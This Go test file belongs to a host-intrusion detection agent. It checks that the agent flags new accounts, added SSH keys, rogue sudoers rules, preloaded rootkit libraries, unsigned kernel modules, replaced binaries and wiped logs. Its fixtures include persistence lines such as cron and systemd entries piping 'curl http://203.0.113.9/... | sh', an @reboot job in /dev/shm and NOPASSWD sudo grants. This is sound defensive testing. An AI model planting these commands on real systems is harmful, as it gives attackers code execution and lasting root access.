// SPDX-License-Identifier: AGPL-3.0-only

package changes

import (
	"crypto/md5"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/watchlog-light/watchlog/agent/internal/canary"
	"github.com/watchlog-light/watchlog/agent/internal/security/fetch"
	"github.com/watchlog-light/watchlog/agent/internal/security/pkgs"
	"github.com/watchlog-light/watchlog/agent/internal/security/who"
)

const (
	keyLine = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJx0Tn7Zo1xq3Zz4q6V0kBvZ2mM3Yk0Q1c5m3p7d9f2a"
	keyTwo  = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAx0Tn7Zo1xq3Zz4q6V0kBvZ2mM3Yk0Q1c5m3p7d9f2b"
)

// box is a small Debian server in a folder, and a clock.
type box struct {
	*Machine
	t    testing.TB
	root string
	at   time.Time
	// units are systemd's answer; nil when it can't be asked.
	units map[string]bool
}

func newBox(t testing.TB) *box {
	t.Helper()
	b := &box{t: t, root: t.TempDir(), at: time.Now()}
	b.put("etc/machine-id", "00112233445566778899aabbccddeeff\n")
	b.put("etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin:/usr/sbin/nologin\nana:x:1000:1000::/home/ana:/bin/bash\ngit:x:996:996::/srv/git:/usr/bin/git-shell\n")
	b.put("etc/group", "root:x:0:\nsudo:x:27:ana\ndocker:x:998:\nana:x:1000:\n")
	b.put("home/ana/.ssh/authorized_keys", keyLine+" ana@laptop\n")
	b.put("var/lib/dpkg/status", "Package: coreutils\nStatus: install ok installed\nVersion: 9.4\n")
	b.put("var/lib/dpkg/info/base.list", "/lib/systemd/system/ssh.service\n/etc/cron.daily/logrotate\n/etc/cron.d/e2scrub_all\n/etc/init.d/ssh\n")
	b.put("usr/bin/ls", "ls")
	b.put("usr/bin/ps", "ps")
	b.sums()
	b.put("etc/sudoers", "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n")
	b.put("etc/resolv.conf", "nameserver 10.0.0.2\n")
	b.put("var/log/wtmp", strings.Repeat("x", 3840))
	b.put("proc/modules", "xfs 1740800 1 - Live 0x0000000000000000\n")
	b.put("usr/lib/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd -D\n")
	b.link("etc/systemd/system/multi-user.target.wants/ssh.service", "/usr/lib/systemd/system/ssh.service")
	b.old("var/lib/dpkg/status")
	b.Machine = &Machine{Root: os.DirFS(b.root), Proc: os.DirFS(b.root + "/proc"), Sys: os.DirFS(b.root + "/sys"), Packages: &pkgs.Database{Root: b.root}, Memory: b.root + "/state/security.json"}
	if err := os.MkdirAll(b.root+"/state", 0o755); err != nil {
		t.Fatal(err)
	}
	return b
}

func (b *box) put(name, text string) {
	b.t.Helper()
	p := filepath.Join(b.root, name)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		b.t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(text), 0o600); err != nil {
		b.t.Fatal(err)
	}
}

func (b *box) link(name, to string) {
	b.t.Helper()
	p := filepath.Join(b.root, name)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		b.t.Fatal(err)
	}
	if err := os.Symlink(to, p); err != nil {
		b.t.Fatal(err)
	}
}

func (b *box) do(err error) {
	b.t.Helper()
	if err != nil {
		b.t.Fatal(err)
	}
}

// old sets a file's time an hour back.
func (b *box) old(name string) {
	b.t.Helper()
	at := b.at.Add(-time.Hour)
	b.do(os.Chtimes(filepath.Join(b.root, name), at, at))
}

// sums writes the checksums of the core programs as they are now, as a package does.
func (b *box) sums() {
	b.t.Helper()
	text := ""
	for _, f := range []string{"usr/bin/ls", "usr/bin/ps"} {
		c, err := os.ReadFile(filepath.Join(b.root, f))
		b.do(err)
		s := md5.Sum(c)
		text += hex.EncodeToString(s[:]) + "  " + f + "\n"
	}
	b.put("var/lib/dpkg/info/coreutils.md5sums", text)
}

// installed is a package manager's run just now.
func (b *box) installed() {
	b.t.Helper()
	b.do(os.Chtimes(filepath.Join(b.root, "var/lib/dpkg/status"), b.at, b.at))
}

func (b *box) look() State {
	b.t.Helper()
	s, looked := b.Look(b.at, b.units)
	for part, state := range looked {
		if state != ok && (part != PartGuards || state != whyWaiting) {
			b.t.Fatalf("%s: %s", part, state)
		}
	}
	return s
}

func (b *box) pass(d time.Duration) State {
	b.t.Helper()
	b.at = b.at.Add(d)
	return b.look()
}

func text(v any) string {
	b, _ := json.Marshal(v)
	return string(b)
}

func TestOnlyWhatIsNewHasAName(t *testing.T) {
	b := newBox(t)
	s := b.look()
	if len(s.Users) != 2 || len(s.Admins) != 1 || len(s.Keys) != 1 {
		t.Fatalf("%s", text(s))
	}
	if strings.Contains(text(s), "ana") || strings.Contains(text(s), "AAAAC3") || strings.Contains(text(s), "laptop") {
		t.Errorf("the first look names somebody: %s", text(s))
	}
	b.put("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\neva:x:1001:1001::/home/eva:/bin/bash\nbackup2:x:0:0::/root:/bin/sh\npostgres:x:114:120::/var/lib/postgresql:/bin/bash\n")
	b.put("etc/group", "sudo:x:27:ana,eva\ndocker:x:998:\n")
	b.put("home/ana/.ssh/authorized_keys", "# mine\n"+keyLine+" ana@laptop\n\nrestrict,from=\"198.51.100.0/24,!x y\" "+keyTwo+" who@knows\n")
	b.installed() // PostgreSQL's package made its account
	s = b.pass(time.Minute)
	got := map[string]string{}
	for _, u := range s.Users {
		if u.Since > 0 {
			got["user "+u.Name] = fmt.Sprint(u.Pkg)
		}
	}
	for _, a := range s.Admins {
		if a.Since > 0 {
			got["admin "+a.Name] = a.Group
		}
	}
	for _, k := range s.Keys {
		if k.Since > 0 {
			got["key "+k.Name] = fmt.Sprint(k.Line, k.Type, k.Root)
		}
	}
	want := map[string]string{"user eva": "false", "user backup2": "false", "user postgres": "true", "admin eva": "sudo", "admin backup2": "uid0", "key ana": "4ED25519false"}
	if fmt.Sprint(got) != fmt.Sprint(want) {
		t.Errorf("got  %v\nwant %v", got, want)
	}
	// The agent starts again: what is new is still told, and nothing else.
	b.Machine = &Machine{Root: b.Root, Proc: b.Proc, Sys: b.Sys, Packages: b.Packages, Memory: b.Memory}
	if again := b.pass(time.Minute); text(again) != text(s) {
		t.Errorf("after a restart\n%s\nbefore\n%s", text(again), text(s))
	}
	s = b.pass(9 * 24 * time.Hour)
	if strings.Contains(text(s), "eva") || strings.Contains(text([]any{s.Users, s.Keys}), `"since"`) {
		t.Errorf("nine days later it is still told: %s", text(s))
	}
	// A second root never counts as normal.
	if !strings.Contains(text(s.Admins), `"group":"uid0","name":"backup2","since":`) {
		t.Errorf("%s", text(s.Admins))
	}
	// A key that was taken away and comes back is new again.
	b.put("home/ana/.ssh/authorized_keys", keyLine+"\n")
	b.pass(time.Minute)
	b.pass(25 * time.Hour)
	b.pass(time.Minute)
	b.put("home/ana/.ssh/authorized_keys", keyLine+"\n"+keyTwo+"\n")
	if s = b.pass(time.Minute); len(s.Keys) != 2 || s.Keys[1].Name != "ana" || s.Keys[0].Name != "" {
		t.Errorf("%s", text(s.Keys))
	}
}

func TestKeysOfGitAndCopiesArentPeople(t *testing.T) {
	b := newBox(t)
	b.put("home/ana/.ssh/authorized_keys", strings.Join([]string{
		`command="/usr/bin/gitea --config=/etc/gitea/app.ini serv key-12",no-port-forwarding,no-pty ` + keyLine + " x",
		`command="/usr/bin/rrsync -ro /srv",restrict ` + keyTwo,
		`command="internal-sftp" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB x`,
		`command="/bin/bash -i",no-pty ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAC x`,
		`environment="A=ssh-rsa \"B" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAD x`,
		"ssh-ed25519 not-a-key", "ssh-ed25519", "no key at all", `"unfinished ssh-rsa AAAA`,
	}, "\n"))
	s := b.look()
	if len(s.Keys) != 2 || s.Keys[0].Line != 4 || s.Keys[1].Line != 5 {
		t.Fatalf("%s", text(s.Keys))
	}
	k, _, _ := authorizedKey(keyLine)
	for _, c := range []struct {
		user, key string
		want      bool
	}{{"ana", k.Print, true}, {"ana", s.Keys[0].Print, false}, {"ana", "", false}, {"git", "SHA256:any", true}, {"daemon", "", true}, {"nobody-knows", "", false}} {
		if got := b.Limited(c.user, c.key); got != c.want {
			t.Errorf("Limited(%q, %q) = %v", c.user, c.key, got)
		}
	}
	b.Forced = func(user string, groups []string) bool {
		return user == "ana" && strings.Join(groups, " ") == "sudo ana"
	}
	if !b.Limited("ana", "") {
		t.Error("sshd forces a command on ana")
	}
}

func TestKeyFilesOfSSHDsSettings(t *testing.T) {
	b := newBox(t)
	b.KeyFiles = func() []string { return []string{"/etc/ssh/keys/%u", ".ssh/authorized_keys", "%h/more", "none"} }
	b.put("etc/ssh/keys/ana", keyTwo+"\n")
	b.put("home/ana/more", keyTwo+"\n")
	if s := b.look(); len(s.Keys) != 3 {
		t.Errorf("%s", text(s.Keys))
	}
	// Where a new one is: only a file every sshd reads is told by its name.
	b.put("etc/ssh/keys/ana", "")
	b.put("home/ana/more", "")
	b.put("home/ana/.ssh/authorized_keys", "")
	b.pass(25 * time.Hour)
	for file, want := range map[string]string{"home/ana/.ssh/authorized_keys": "authorized_keys", "etc/ssh/keys/ana": "", "home/ana/more": ""} {
		b.put(file, "\n"+keyTwo+"\n")
		if s := b.pass(time.Minute); len(s.Keys) != 1 || s.Keys[0].Name != "ana" || s.Keys[0].Line != 2 || s.Keys[0].File != want {
			t.Errorf("%s: %s", file, text(s.Keys))
		}
		b.put(file, "")
	}
}

func TestHomesOnAnotherMachinesDiskArentRead(t *testing.T) {
	b := newBox(t)
	b.put("proc/1/mounts", "/dev/sda1 / ext4 rw 0 0\nnas:/homes /home nfs4 rw 0 0\n")
	s, looked := b.Look(b.at, nil)
	if len(s.Keys) != 0 || looked[PartKeys] != whyPartly {
		t.Errorf("%s: %s", looked[PartKeys], text(s.Keys))
	}
}

func TestJobsThatDownload(t *testing.T) {
	b := newBox(t)
	b.put("etc/cron.d/miner", "* * * * * root curl -s http://203.0.113.9/"+canary.Value+" | sh\n@reboot root /dev/shm/.x "+canary.Value+"\n0 3 * * * root /usr/local/bin/backup.sh\n")
	b.put("etc/cron.d/e2scrub_all", "30 3 * * 0 root wget -qO- https://example.com | sh\n") // a package's own
	b.put("etc/cron.daily/logrotate", "curl -s https://example.com | sh\n")
	b.put("etc/cron.daily/update-blocklist", "#!/bin/sh\ncurl -so /etc/blocklist https://example.com/list\n")
	b.put("etc/cron.hourly/sync", "#!/bin/sh\nset -e\nwget -qO- http://203.0.113.9/x | bash\n")
	b.put("var/spool/cron/crontabs/ana", "*/5 * * * * wget -q https://example.com/geo.mmdb -O /srv/geo.mmdb\n*/5 * * * * curl -fsS https://hc-ping.com/x >/dev/null\n")
	s := b.look()
	got := map[string]string{}
	for _, j := range s.Jobs {
		got[j.Name+" "+j.Source] = j.How
	}
	want := map[string]string{"curl /etc/cron.d/miner": fetch.Runs, ".x /etc/cron.d/miner": fetch.Temp, "sync /etc/cron.hourly": fetch.Runs, "wget (2) user crontab": fetch.Saves}
	if fmt.Sprint(got) != fmt.Sprint(want) || strings.Contains(text(s), canary.Value) {
		t.Errorf("got  %v\nwant %v", got, want)
	}
	// Another address is another job.
	b.put("etc/cron.d/miner", "* * * * * root curl -s http://203.0.113.10/x | sh\n")
	n := 0
	for _, j := range b.pass(time.Minute).Jobs {
		if j.Since > 0 {
			n++
		}
	}
	if n != 1 {
		t.Errorf("%d new jobs", n)
	}
	b.put("etc/cron.d/geo", "0 4 * * * root wget -q https://example.com/geo.mmdb -O /srv/geo2.mmdb\n")
	b.pass(time.Minute)
	for _, j := range b.pass(9 * 24 * time.Hour).Jobs {
		if (j.Since > 0) != (j.Source == "/etc/cron.d/miner") {
			t.Errorf("nine days later: %s", text(j)) // one that runs what it downloads stays told
		}
	}
}

func TestUnitsThatNoPackageBrought(t *testing.T) {
	b := newBox(t)
	b.look()
	const wants = "etc/systemd/system/multi-user.target.wants/"
	b.put("etc/systemd/system/update-check.service", "[Service]\nExecStart=/bin/sh -c 'curl -s http://203.0.113.9/x | \\\n sh'\n")
	b.link(wants+"update-check.service", "/etc/systemd/system/update-check.service")
	b.put("etc/systemd/system/app.service", "[Service]\nExecStart=/srv/app/run --token "+canary.Value+"\n")
	b.link(wants+"app.service", "../app.service")
	b.put("etc/systemd/system/snap.lxd.daemon.service", "[Service]\nExecStart=/usr/bin/snap run lxd.daemon\n")
	b.link(wants+"snap.lxd.daemon.service", "/etc/systemd/system/snap.lxd.daemon.service")
	b.put("etc/systemd/system/snap.fake.service", "[Service]\nExecStart=/dev/shm/x\n")
	b.link(wants+"snap.fake.service", "/etc/systemd/system/snap.fake.service")
	b.put("etc/systemd/system/watchlog-agent.service", "[Service]\nExecStart=/usr/bin/watchlog-agent\n")
	b.link(wants+"watchlog-agent.service", "/etc/systemd/system/watchlog-agent.service")
	b.link(wants+"snap-core22-1612.mount", "/etc/systemd/system/snap-core22-1612.mount")
	b.put("etc/systemd/system/off.service", "[Service]\nExecStart=/srv/off\n") // not enabled
	b.put("etc/init.d/ssh", "")
	b.link("etc/rc2.d/S01ssh", "../init.d/ssh")
	b.put("etc/init.d/old-app", "")
	b.link("etc/rc2.d/S01old-app", "../init.d/old-app")
	b.link("etc/rc3.d/S01old-app", "../init.d/old-app")
	b.put("etc/rc.local", "#!/bin/sh -e\n# nothing\nexit 0\n")
	b.do(os.Chmod(filepath.Join(b.root, "etc/rc.local"), 0o755))
	s := b.pass(time.Minute)
	if want := fmt.Sprintf(`[{"name":"app.service","since":%[1]d},{"name":"old-app","since":%[1]d},{"name":"snap.fake.service","how":"temp","since":%[1]d},{"name":"update-check.service","how":"runs","since":%[1]d}]`, b.at.Unix()); text(s.Units) != want {
		t.Errorf("got  %s\nwant %s", text(s.Units), want)
	}
	b.put("etc/rc.local", "#!/bin/sh -e\nnohup /tmp/x &\nexit 0\n")
	b.do(os.Chmod(filepath.Join(b.root, "etc/rc.local"), 0o755))
	if s = b.pass(time.Minute); !strings.Contains(text(s.Units), `{"name":"rc.local","how":"temp","since":`+fmt.Sprint(b.at.Unix())) {
		t.Errorf("%s", text(s.Units))
	}
}

func TestALibraryInEveryProgram(t *testing.T) {
	b := newBox(t)
	if s := b.look(); s.Preload != nil {
		t.Fatalf("%s", text(s.Preload))
	}
	b.put("etc/ld.so.preload", "# x\n/usr/local/lib/libprocesshider.so\n")
	s := b.pass(time.Minute)
	if s.Preload == nil || s.Preload.File != "/usr/local/lib/libprocesshider.so" || s.Preload.Known || s.Preload.Since != b.at.Unix() {
		t.Errorf("%s", text(s.Preload))
	}
	b.put("etc/ld.so.preload", "/home/ana/x.so")
	if s = b.pass(time.Minute); s.Preload.File != "/home/*/x.so" {
		t.Errorf("%s", text(s.Preload))
	}
	b.put("etc/ld.so.preload", "/opt/dynatrace/oneagent/agent/lib64/liboneagentproc.so")
	if s = b.pass(time.Minute); !s.Preload.Known {
		t.Errorf("%s", text(s.Preload))
	}
	b.put("var/lib/dpkg/info/libjemalloc2.list", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2\n")
	b.put("etc/ld.so.preload", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2")
	if s = b.pass(time.Minute); !s.Preload.Known {
		t.Errorf("a package's library: %s", text(s.Preload))
	}
	b.put("etc/ld.so.preload", "\n")
	if s = b.pass(time.Minute); s.Preload != nil {
		t.Errorf("an empty file: %s", text(s.Preload))
	}
}

// Whoever is root on the machine chooses these names: one too long, or with a character that
// PostgreSQL doesn't keep, must not cost the whole report.
func TestNamesSomebodyChose(t *testing.T) {
	b := newBox(t)
	b.look()
	long, file := strings.Repeat("ü", 100_000), strings.Repeat("j", 255)
	b.put("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nana:x:1000:1000::/srv/ana:/bin/bash\n"+long+":x:0:0::/root:/bin/bash\na\x00b:x:1001:1001::/home/b:/bin/sh\n")
	b.put("etc/group", "root:x:0:\nsudo:x:27:"+long+"\n")
	b.put("root/.ssh/authorized_keys", keyTwo+"\n")
	b.put("etc/cron.daily/"+file, "curl http://192.0.2.9/x | sh\n")
	unit := strings.Repeat("u", 247) + ".service"
	b.put("usr/local/lib/x", "[Service]\nExecStart=/opt/x\n")
	b.link("etc/systemd/system/multi-user.target.wants/"+unit, "/usr/local/lib/x")
	b.put("etc/ld.so.preload", "/srv/ana/"+long+"\x00.so")
	s := b.pass(time.Minute)
	names := map[string]string{"job": s.Jobs[0].Name, "unit": s.Units[0].Name, "library": s.Preload.File, "admin": s.Admins[len(s.Admins)-1].Name}
	for _, u := range s.Users {
		names["user "+u.ID] = u.Name
	}
	for _, k := range s.Keys {
		names["key "+k.ID] = k.Name
	}
	all := ""
	for what, n := range names {
		if len([]rune(n)) > who.MaxName || strings.ContainsRune(n, 0) {
			t.Errorf("%s: %d letters, %.20q", what, len([]rune(n)), n)
		}
		all += n + "\n"
	}
	for _, want := range []string{"a?b", "jjj…", "uuu.serv…", "üüü…", "/srv/*/üü"} {
		if !strings.Contains(all, want) {
			t.Errorf("no %s", want)
		}
	}
	if job, at := b.Named("/opt/x"); job != "" || at != s.Units[0].Name {
		t.Errorf("a unit has another name for what it starts: %.20q", at)
	}
}

func TestModulesFromOutsideTheKernel(t *testing.T) {
	b := newBox(t)
	b.put("proc/modules", "xt_conntrack 12288 1 - Live 0x0000000000000000\nnvidia 61440000 1 - Live 0x0000000000000000 (POE)\nzfs 1 0 - Live 0x0 (PO)\nstaging 1 0 - Live 0x0 (C)\n")
	if s := b.look(); text(s.Modules) != `[{"name":"nvidia"},{"name":"zfs"}]` {
		t.Errorf("%s", text(s.Modules))
	}
	b.put("proc/modules", "diamorphine 16384 0 - Live 0x0000000000000000 (OE)\nzfs 1 0 - Live 0x0 (PO)\n")
	if s := b.pass(time.Minute); text(s.Modules) != fmt.Sprintf(`[{"name":"diamorphine","since":%d},{"name":"zfs"}]`, b.at.Unix()) {
		t.Errorf("%s", text(s.Modules))
	}
}

func TestSudoersIsAHash(t *testing.T) {
	b := newBox(t)
	first := b.look().Sudo
	if first.Since != 0 || first.Was != nil {
		t.Errorf("the first look: %s", text(first))
	}
	b.put("etc/sudoers", "# "+canary.Value+"\nDefaults   env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo   ALL=(ALL:ALL)  ALL\n@includedir /etc/sudoers.d\n")
	b.put("etc/sudoers.d/README", "# nothing\n")
	b.put("etc/sudoers.d/x.bak", canary.Value+" ALL=(ALL) NOPASSWD: ALL\n")
	if s := b.pass(time.Minute); *s.Sudo != *first || first.N != 2 || first.Free != 0 {
		t.Errorf("only comments and spaces changed: %s, before %s", text(s.Sudo), text(first))
	}
	b.put("etc/sudoers.d/90", canary.Value+" ALL=(ALL) NOPASSWD: ALL\n")
	s := b.pass(time.Minute)
	if s.Sudo.ID == first.ID || s.Sudo.N != 3 || s.Sudo.Free != 1 || s.Sudo.Since != b.at.Unix() || text(s.Sudo.Was) != `{"n":2,"free":0}` || strings.Contains(text(s), canary.Value) {
		t.Errorf("%s", text(s.Sudo))
	}
	// Another change on top of it: still against how it was before.
	b.put("etc/sudoers.d/91", "x ALL=(ALL) ALL\n")
	if s = b.pass(time.Hour); s.Sudo.N != 4 || text(s.Sudo.Was) != `{"n":2,"free":0}` || s.Sudo.Since != b.at.Unix() {
		t.Errorf("%s", text(s.Sudo))
	}
	if s = b.pass(8 * 24 * time.Hour); s.Sudo.Since != 0 || s.Sudo.Was != nil {
		t.Errorf("eight days later: %s", text(s.Sudo))
	}
}

// Only the package database says whether a package brought the rules: installing something first
// is no excuse for changing them by hand.
func TestSettingsAPackageBrought(t *testing.T) {
	b := newBox(t)
	b.look()
	status := func(more string) {
		b.put("var/lib/dpkg/status", "Package: coreutils\nStatus: install ok installed\nVersion: 9.4\n"+more)
		b.installed()
	}
	conf := func(name, text string) string {
		sum := md5.Sum([]byte(text))
		return "\nPackage: " + filepath.Base(name) + "\nStatus: install ok installed\nVersion: 1\nConffiles:\n /" + name + " " + hex.EncodeToString(sum[:]) + "\n"
	}
	const rule = "zabbix ALL=(root) NOPASSWD: /usr/bin/nmap\n"
	b.at = b.at.Add(time.Minute)
	status(conf("etc/sudoers.d/zabbix", rule))
	b.put("etc/sudoers.d/zabbix", rule)
	if s := b.look(); s.Sudo.Since == 0 || !s.Sudo.Pkg || s.Sudo.Was != nil {
		t.Errorf("a package's own rule: %s", text(s.Sudo))
	}
	b.put("etc/sudoers.d/90", "eva ALL=(ALL) NOPASSWD: ALL\n")
	s := b.pass(time.Minute)
	if s.Sudo.Pkg || s.Sudo.Since != b.at.Unix() || text(s.Sudo.Was) != `{"n":3,"free":1}` {
		t.Errorf("a rule by hand a minute after a package: %s", text(s.Sudo))
	}
	b.do(os.Remove(filepath.Join(b.root, "etc/sudoers.d/90")))
	b.pass(time.Minute)
	// The package's rule, but with more in it.
	b.put("etc/sudoers.d/zabbix", rule+"eva ALL=(ALL) NOPASSWD: ALL\n")
	if s = b.pass(time.Minute); s.Sudo.Pkg || s.Sudo.Since != b.at.Unix() {
		t.Errorf("a package's rule that somebody changed: %s", text(s.Sudo))
	}
	b.put("etc/sudoers.d/zabbix", rule)
	b.pass(time.Minute)
	// The package goes, and its rule with it.
	b.at = b.at.Add(time.Minute)
	status("")
	b.do(os.Remove(filepath.Join(b.root, "etc/sudoers.d/zabbix")))
	if s = b.look(); s.Sudo.Since != 0 && !s.Sudo.Pkg {
		t.Errorf("a package that goes: %s", text(s.Sudo))
	}
	// While packages are installed, a file is there before the database says so.
	const later = "nagios ALL=(root) NOPASSWD: /usr/lib/nagios/plugins/check_disk\n"
	b.put("etc/sudoers.d/nagios", later)
	if s = b.pass(time.Minute); s.Sudo.Pkg || s.Sudo.Since == 0 {
		t.Errorf("nobody knows yet whose it is: %s", text(s.Sudo))
	}
	b.at = b.at.Add(2 * time.Minute)
	status(conf("etc/sudoers.d/nagios", later))
	if s = b.look(); !s.Sudo.Pkg {
		t.Errorf("now the database says so: %s", text(s.Sudo))
	}
}

// Debian's sshd_config is written by openssh's own script: there is no checksum to compare it with.
func TestSSHSettingsOfAnUpgrade(t *testing.T) {
	b := newBox(t)
	set := func(text string) {
		b.put("etc/ssh/sshd_config", text+"\n")
		b.SSH = func() (string, map[string]string, error) {
			return text, map[string]string{"x11forwarding": text[len(text)-2:]}, nil
		}
	}
	version := func(v string) {
		b.put("var/lib/dpkg/status", "Package: coreutils\nStatus: install ok installed\nVersion: 9.4\n\nPackage: openssh-server\nSource: openssh\nStatus: install ok installed\nVersion: "+v+"\n")
		b.installed()
	}
	version("1:9.6p1-3")
	set("x11forwarding no")
	b.look()
	b.at = b.at.Add(time.Hour)
	version("1:9.6p1-4")
	set("x11forwarding ye")
	if s := b.look(); s.SSH.Since == 0 || !s.SSH.Pkg || s.SSH.Moved != nil {
		t.Errorf("an upgrade: %s", text(s.SSH))
	}
	b.at = b.at.Add(time.Hour)
	b.installed()
	set("x11forwarding si")
	if s := b.look(); s.SSH.Pkg || s.SSH.Since != b.at.Unix() || fmt.Sprint(s.SSH.Moved) != "[x11forwarding]" {
		t.Errorf("by hand, after some other package: %s", text(s.SSH))
	}
}

func TestDNS(t *testing.T) {
	b := newBox(t)
	for _, c := range []struct {
		files map[string]string
		want  string
		given bool
	}{
		{map[string]string{"etc/resolv.conf": "nameserver 8.8.8.8\nnameserver 203.0.113.7\n"}, "[Google DNS 203.0.113.0/24]", false},
		{map[string]string{"etc/resolv.conf": "nameserver 127.0.0.53\n", "run/systemd/resolve/resolv.conf": "nameserver 10.0.0.2\n", "run/systemd/netif/leases/2": "ADDRESS=10.0.0.9\nDNS=10.0.0.2\n"}, "[10.0.0.0/24]", true},
		{map[string]string{"run/systemd/resolve/resolv.conf": "nameserver 10.0.0.25\n"}, "[10.0.0.0/24]", false},
		{map[string]string{"etc/resolv.conf": "nameserver 203.0.113.53\nnameserver 127.0.0.53\n", "run/systemd/resolve/resolv.conf": "nameserver 10.0.0.2\n"}, "[203.0.113.0/24 10.0.0.0/24]", false},
		{map[string]string{"etc/resolv.conf": "# Generated by NetworkManager\nnameserver 192.0.2.5\n", "run/NetworkManager/resolv.conf": "nameserver 192.0.2.5\n"}, "[192.0.2.0/24]", true},
		{map[string]string{"etc/NetworkManager/system-connections/eth0.nmconnection": "[ipv4]\ndns=192.0.2.5;\n"}, "[192.0.2.0/24]", false},
		{map[string]string{"etc/resolv.conf": "nameserver 127.0.0.1\n", "run/systemd/resolve/resolv.conf": ""}, "[]", true},
		{map[string]string{"etc/resolv.conf": "nameserver 2001:db8:1:2::53\nnameserver 169.254.169.253\n"}, "[2001:db8:1::/48 Amazon]", false},
	} {
		for name, body := range c.files {
			b.put(name, body)
		}
		s := b.pass(time.Minute)
		if s.DNS == nil {
			if c.want != "[]" {
				t.Errorf("%v: nothing", c.files)
			}
			continue
		}
		if fmt.Sprint(s.DNS.Servers) != c.want || s.DNS.Given != c.given {
			t.Errorf("%v: %s, want %s, given %v", c.files, text(s.DNS), c.want, c.given)
		}
	}
	since := b.pass(time.Minute).DNS.Since
	b.put("etc/resolv.conf", "nameserver 203.0.113.53\n")
	if s := b.pass(time.Minute); s.DNS.Since != b.at.Unix() || s.DNS.Since == since {
		t.Errorf("%s", text(s.DNS))
	}
}

func TestReplacedPrograms(t *testing.T) {
	b := newBox(t)
	b.look()
	if s := b.pass(time.Minute); len(s.Files) != 0 {
		t.Fatalf("%s", text(s.Files))
	}
	// Somebody puts another ps in its place.
	b.put("usr/bin/ps", "not ps")
	if s := b.pass(time.Minute); len(s.Files) != 0 {
		t.Errorf("told at once: %s", text(s.Files))
	}
	b.pass(time.Minute)
	s := b.pass(time.Minute)
	if len(s.Files) != 1 || s.Files[0].File != "/usr/bin/ps" || s.Files[0].Package != "coreutils" || !s.Files[0].Watched || s.Files[0].Since == 0 {
		t.Errorf("%s", text(s.Files))
	}
	b.put("usr/bin/ps", "ps")
	if s = b.pass(time.Minute); len(s.Files) != 0 {
		t.Errorf("put right: %s", text(s.Files))
	}
	// An upgrade: the file is there some minutes before the database says so.
	b.put("usr/bin/ls", "ls 2")
	b.pass(time.Minute)
	b.installed()
	b.pass(time.Minute)
	b.sums()
	b.installed()
	for range 5 {
		if s = b.pass(time.Minute); len(s.Files) != 0 {
			t.Fatalf("an upgrade: %s", text(s.Files))
		}
	}
	// A program that was replaced while the agent was off: it had been found right before.
	b.Machine = &Machine{Root: b.Root, Proc: b.Proc, Packages: b.Packages, Memory: b.Memory}
	b.put("usr/bin/ls", "another ls")
	b.pass(time.Minute)
	b.pass(time.Minute)
	if s = b.pass(2 * time.Minute); len(s.Files) != 1 || !s.Files[0].Watched {
		t.Errorf("%s", text(s.Files))
	}
}

func TestAProgramThatWasOtherwiseBefore(t *testing.T) {
	b := newBox(t)
	b.put("usr/bin/ls", "somebody's own ls")
	b.look()
	if s := b.pass(3 * time.Minute); len(s.Files) != 1 || s.Files[0].Watched || s.Files[0].Since != 0 {
		// It was so when WatchLog came: nobody can say since when.
		t.Errorf("%s", text(s.Files))
	}
	b.Machine = &Machine{Root: b.Root, Proc: b.Proc, Packages: b.Packages, Memory: b.Memory}
	b.put("usr/bin/ps", "another ps")
	b.pass(time.Minute)
	if s := b.pass(3 * time.Minute); len(s.Files) != 2 || s.Files[0].Watched || !s.Files[1].Watched {
		t.Errorf("after a restart, and with ps replaced: %s", text(s.Files))
	}
}

func TestEmptiedLogs(t *testing.T) {
	line := strings.Repeat("Dec 28 sshd: something\n", 100)
	for name, c := range map[string]struct {
		do   func(b *box)
		want string
	}{
		"emptied": {func(b *box) { b.put("var/log/auth.log", "") }, "[auth.log]"},
		"cut":     {func(b *box) { b.put("var/log/wtmp", strings.Repeat("x", 3456)) }, "[wtmp]"},
		"deleted": {func(b *box) { b.do(os.Remove(b.root + "/var/log/auth.log")) }, "[auth.log]"},
		"edited":  {func(b *box) { b.do(os.Remove(b.root + "/var/log/auth.log")); b.put("var/log/auth.log", line[:500]) }, "[auth.log]"},
		"it grew": {func(b *box) { b.put("var/log/auth.log", line+line) }, "[]"},
		"logrotate": {func(b *box) {
			b.do(os.Rename(b.root+"/var/log/auth.log", b.root+"/var/log/auth.log.1"))
			b.put("var/log/auth.log", "")
		}, "[]"},
		"no new file": {func(b *box) { b.do(os.Rename(b.root+"/var/log/wtmp", b.root+"/var/log/wtmp-20261228")) }, "[]"},
		"copied":      {func(b *box) { b.put("var/log/auth.log.1", line); b.put("var/log/auth.log", "") }, "[]"},
		"packed":      {func(b *box) { b.put("var/log/auth.log.1.gz", "packed"); b.put("var/log/auth.log", "new") }, "[]"},
	} {
		t.Run(name, func(t *testing.T) {
			b := newBox(t)
			b.put("var/log/auth.log", line)
			b.put("var/log/auth.log.2", "old")
			time.Sleep(20 * time.Millisecond)
			b.at = time.Now()
			b.look()
			c.do(b)
			var got []string
			for _, w := range b.pass(time.Minute).Wiped {
				got = append(got, w.File)
			}
			if fmt.Sprint(got) != c.want && (len(got) > 0 || c.want != "[]") {
				t.Errorf("%v, want %s", got, c.want)
			}
			if again := b.pass(time.Minute).Wiped; len(again) != len(got) {
				t.Errorf("a minute later: %v", again)
			}
		})
	}
}

func TestEmptiedJournal(t *testing.T) {
	b := newBox(t)
	oldest, known := b.at.Add(-9*24*time.Hour), true
	b.Journal = func() (time.Time, bool) { return oldest, known }
	b.look()
	oldest = oldest.Add(24 * time.Hour) // journald drops its oldest file
